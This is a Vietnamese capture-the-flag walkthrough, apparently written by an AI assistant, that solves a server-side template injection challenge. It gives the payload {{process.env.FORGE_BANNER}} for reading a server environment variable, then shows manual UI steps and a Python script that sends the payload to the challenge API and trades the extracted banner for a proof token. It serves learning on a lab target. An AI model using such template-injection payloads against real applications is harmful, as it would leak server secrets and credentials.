Chào bạn, bài CTF này khai thác một lỗ hổng web rất phổ biến và nguy hiểm: **Server-Side Template Injection (SSTI)**.

### Phân tích lỗ hổng:
1. **Lỗ hổng SSTI:** Ứng dụng cho phép bạn nhập tên người nhận (`name`), sau đó nó đưa thẳng tên này vào một Template Engine (công cụ tạo mẫu HTML/Văn bản) để render.
2. **Dấu hiệu:** Gợi ý số 1 nói rằng bạn có thể thử nhập `{{7*7}}`. Nếu nó trả về `49` thay vì nguyên văn `{{7*7}}`, tức là server đã **thực thi** đoạn mã toán học bên trong dấu ngoặc nhọn.
3. **Mục tiêu:** Gợi ý số 2 và thông báo từ API nói rằng môi trường thực thi (context) vô tình làm lộ biến `process.env` (biến môi trường của máy chủ). Mục tiêu của chúng ta là lấy giá trị của biến `FORGE_BANNER` nằm bên trong `process.env`.

Do đó, Payload để khai thác lỗ hổng này chính là: **`{{process.env.FORGE_BANNER}}`**

Bạn có thể giải quyết bài này bằng **1 trong 2 cách** rất đơn giản như sau:

---

### Cách 1: Làm trực tiếp trên giao diện Web (Rất nhanh)

1. Tại ô **Recipient name (template input)**, bạn nhập đoạn payload sau:
   ```text
   {{process.env.FORGE_BANNER}}
   ```
2. Bấm nút **POST /render**.
3. Nhìn xuống bảng **Response**, ứng dụng sẽ thực thi mã và nhả ra một đoạn văn bản chứa chuỗi **32 ký tự Hex** (đó chính là `FORGE_BANNER`). Thậm chí mã Javascript của trang web còn thông minh tới mức tự động bắt chuỗi 32 ký tự này và điền sẵn vào ô **FORGE_BANNER (extracted)** cho bạn.
4. Bấm tiếp nút **POST /forge** để mang cái banner đi đổi lấy Proof.
5. Mã **Proof code** sẽ hiện ra trong bảng Response (`forge_token`). Bạn chỉ việc copy nó, dán xuống ô **Proof code** dưới cùng và bấm **Claim flag** là xong!

---

### Cách 2: Giải tự động bằng Python
Nếu bạn thích dùng Script (rất hữu ích để lưu lại làm tài liệu học tập cho các bài SSTI khác), bạn có thể chạy file `solve_ssti.py` với nội dung như sau:

```python
import requests
import re

seed = "91091573157137ab1ce5686cb85ab5c7f5bf9e0452ebb01e20417fb54f643bca"
url = "https://hackforachangeruntime.vercel.app/api/cash-transfer-forge"

# Bước 1: Khai thác SSTI để đọc biến môi trường process.env.FORGE_BANNER
print("[*] 1. Khai thác SSTI để lấy FORGE_BANNER...")
render_url = f"{url}?seed={seed}&action=render"
payload = {"name": "{{process.env.FORGE_BANNER}}"}

res_render = requests.post(render_url, json=payload).json()
rendered_text = res_render.get('rendered', '')

print(f"    -> Nội dung Server render ra: {rendered_text}")

# Trích xuất đoạn mã 32 ký tự hex từ đoạn text server trả về
banner_match = re.search(r'\b[a-f0-9]{32}\b', rendered_text)

if banner_match:
    forge_banner = banner_match.group(0)
    print(f"[+] Đã tìm thấy FORGE_BANNER: {forge_banner}")
    
    # Bước 2: Gửi Banner này lên endpoint /forge để đổi lấy Proof Code
    print("\n[*] 2. Đổi Banner lấy Proof Code...")
    forge_url = f"{url}?seed={seed}&action=forge"
    res_forge = requests.post(forge_url, json={"banner": forge_banner}).json()
    
    if 'forge_token' in res_forge:
        print(f"\n🎉 THÀNH CÔNG! MÃ PROOF CODE CỦA BẠN LÀ: {res_forge['forge_token']}")
    else:
        print(f"[-] Lỗi khi lấy Proof: {res_forge}")
else:
    print("[-] Không tìm thấy Banner 32 ký tự trong phản hồi. Hãy kiểm tra lại Payload.")
```

Chạy lệnh `python3 solve_ssti.py`, copy chuỗi Proof Code ở dòng cuối cùng và nộp lên là lấy Cờ thành công! Bài này khá thư giãn so với bài Mật mã Cipher ở trên. Chúc bạn làm tốt!